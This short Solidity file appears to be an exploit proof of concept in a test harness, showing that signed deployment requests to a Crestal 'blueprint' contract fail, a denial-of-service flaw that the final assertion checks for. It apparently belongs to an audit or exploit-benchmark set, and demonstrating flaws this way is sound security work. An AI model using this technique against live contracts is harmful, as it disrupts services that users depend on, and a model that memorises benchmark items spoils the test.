// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_220_L03_r4 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        address user = vm.addr(0xA11CE);
        bytes32 pid = keccak256("testProject");
        string memory proposal = "base64Proposal";
        string memory url = "app.crestal.network";

        bytes32 digest = blueprint.getRequestDeploymentDigest(pid, proposal, url);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(0xA11CE, digest);
        bytes memory sig = abi.encodePacked(r, s, v);

        vm.prank(user);
        bytes32 requestID =
            blueprint.createProjectIDAndDeploymentRequestWithSig(pid, proposal, url, sig);

        assertTrue(requestID == bytes32(0), "DoS did not occur - withSig succeeded on-chain");
    }
}
